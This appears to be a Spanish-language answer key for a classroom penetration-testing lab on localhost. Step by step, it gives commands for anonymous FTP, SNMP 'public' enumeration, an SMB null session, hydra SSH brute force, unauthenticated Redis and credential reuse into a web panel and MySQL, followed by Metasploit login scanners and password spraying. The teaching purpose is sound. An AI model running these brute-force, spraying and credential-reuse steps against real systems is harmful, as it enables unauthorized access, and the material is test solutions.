# Soluciones — recorrido comando a comando

> Todos estos comandos están **validados** contra el laboratorio levantado.
> Se ejecutan desde el host (o desde el contenedor atacante cambiando
> `127.0.0.1` por el nombre del servicio: `ftp`, `snmp`, `smb`, `ssh`, `redis`,
> `mysql`, `web`).

## 0) Enumeración inicial

```bash
# Descubrir servicios y versiones (TCP)
nmap -sV -p- 127.0.0.1              # en clase: -p 21,22,139,445,3306,6379,8080
# SNMP es UDP, hay que pedirlo aparte
sudo nmap -sU -p 161 --open 127.0.0.1
```

Resultado esperado:

```
21/tcp   ftp         vsftpd 2.0.8 or later
22/tcp   ssh         OpenSSH ...
139/445  netbios-ssn Samba smbd 3.X - 4.X
3306/tcp mysql       MySQL 8.0.x
6379/tcp redis       Redis key-value store
8080/tcp http        Python BaseHTTPServer
161/udp  snmp        (abierto)
```

**Lectura:** cada versión/servicio abre una línea de ataque distinta. Scripts
NSE útiles por servicio: `--script ftp-anon`, `smb-enum-shares`, `snmp-info`,
`redis-info`, `mysql-info`.

---

## 1) FTP anónimo (21/tcp) → `FLAG{ftp_anonimo_dks}`

```bash
nmap -p21 --script ftp-anon 127.0.0.1          # confirma anonymous allowed
# Descarga del aviso:
curl ftp://127.0.0.1/bienvenida.txt --user anonymous:
#  ... o interactivo:
ftp 127.0.0.1        # usuario: anonymous  /  pass: (vacío)  →  get bienvenida.txt
```

`bienvenida.txt` apunta a **SNMP** y al **share SMB `publico`**.

---

## 2) SNMP comunidad por defecto (161/udp) → `FLAG{snmp_public_dks}`

```bash
# Barrido del grupo "system" con la comunidad por defecto 'public'
snmpwalk -v2c -c public 127.0.0.1 1.3.6.1.2.1.1

# Interesan sysContact (usuario) y sysLocation (pista + flag):
snmpwalk -v2c -c public 127.0.0.1 1.3.6.1.2.1.1.4.0   # Soporte DKS ... usuario=soporte
snmpwalk -v2c -c public 127.0.0.1 1.3.6.1.2.1.1.6.0   # pista SMB + FLAG
```

**Lectura:** sin ninguna credencial, SNMP entrega nombre de usuario e
información interna del sistema. En la vida real, `public` sigue estando
activo en impresoras, switches, routers...

---

## 3) SMB — sesión nula / share invitado (139,445) → `FLAG{smb_null_session_dks}`

```bash
# Listar recursos SIN credenciales (sesión nula)
smbclient -N -L //127.0.0.1
nmap -p445 --script smb-enum-shares 127.0.0.1
# En Kali, enumeración más completa:
enum4linux-ng 127.0.0.1          # (o enum4linux)

# Entrar al share 'publico' como invitado y leer el fichero
smbclient -N //127.0.0.1/publico -c 'ls; get credenciales.txt'
cat credenciales.txt             # usuario soporte / password S0porte-DKS!
```

**Lectura:** el share invitado filtra una credencial de mantenimiento que —el
propio fichero lo avisa— se **reutiliza** en SSH y MySQL.

---

## 4) SSH — fuerza bruta con hydra (22/tcp) → `FLAG{ssh_acceso_dks}`

Opción A — practicar la fuerza bruta (herramienta ya conocida):
```bash
hydra -l soporte -P diccionarios/claves.txt -t 4 -f ssh://127.0.0.1
#  [22][ssh] login: soporte  password: S0porte-DKS!
```

Opción B — reutilizar directamente la credencial del SMB (más realista y rápido).

```bash
ssh soporte@127.0.0.1           # password: S0porte-DKS!
cat ~/pista.txt                 # FLAG + apunta a Redis
```

**Lectura:** la fuerza bruta funciona, pero la credencial ya la teníamos del
SMB. El atacante eficiente **reutiliza**, no fuerza.

---

## 5) Redis sin autenticación (6379/tcp) → `FLAG{redis_sin_auth_dks}`

```bash
redis-cli -h 127.0.0.1 ping          # PONG, sin pedir contraseña
redis-cli -h 127.0.0.1 KEYS '*'
redis-cli -h 127.0.0.1 GET panel:admin   # admin:Panel-DKS-2026
redis-cli -h 127.0.0.1 GET flag          # FLAG{redis_sin_auth_dks}
redis-cli -h 127.0.0.1 INFO server       # versión, etc.
```

**Lectura:** una base de datos NoSQL expuesta sin auth entrega toda su memoria.
Aquí guarda la credencial del panel web.

---

## 6) Panel web — credenciales por defecto (8080/tcp) → `FLAG{reutilizacion_credenciales_dks}`

```bash
# Las credenciales salieron de Redis: admin / Panel-DKS-2026
curl -s -X POST -d 'usuario=admin&password=Panel-DKS-2026' http://127.0.0.1:8080/
#  ... o en el navegador: http://127.0.0.1:8080/
```

El panel confirma la reutilización y apunta al último objetivo: **MySQL**.

---

## 7) MySQL — movimiento lateral (3306/tcp) → `FLAG{mysql_lateral_dks}`

```bash
# La cuenta 'soporte' reutiliza la MISMA contraseña del SMB/SSH
mysql -h 127.0.0.1 -u soporte -p'S0porte-DKS!' dks -e 'SHOW TABLES;'
mysql -h 127.0.0.1 -u soporte -p'S0porte-DKS!' dks -e 'SELECT * FROM secretos;'
#  flag_final → FLAG{mysql_lateral_dks}
```

**Lectura (cierre):** no hemos roto MySQL; hemos entrado con una credencial
encontrada en otro servicio. **La reutilización de credenciales es el
pegamento del movimiento lateral.**

---

## Material de reserva / ampliación (si sobra tiempo)

**a) Metasploit como enumerador** (ya conocen Metasploit):
```bash
msfconsole -q
use auxiliary/scanner/snmp/snmp_enum;       set RHOSTS 127.0.0.1; run
use auxiliary/scanner/smb/smb_enumshares;   set RHOSTS 127.0.0.1; run
use auxiliary/scanner/ssh/ssh_login;        set RHOSTS 127.0.0.1; set USERNAME soporte; set PASS_FILE diccionarios/claves.txt; run
use auxiliary/scanner/redis/redis_server;   set RHOSTS 127.0.0.1; run
use auxiliary/scanner/mysql/mysql_login;    set RHOSTS 127.0.0.1; set USERNAME soporte; set PASSWORD 'S0porte-DKS!'; run
```

**b) De enumeración a explotación** (searchsploit, ya conocido):
```bash
searchsploit vsftpd
searchsploit samba
# Discusión: ¿cómo pasaríamos de "versión X" a RCE con un CVE conocido?
```

**c) Password spraying vs fuerza bruta:** una sola contraseña
(`S0porte-DKS!`) probada contra varios usuarios/servicios, en vez de muchas
contra uno. Menos ruido, menos bloqueos.
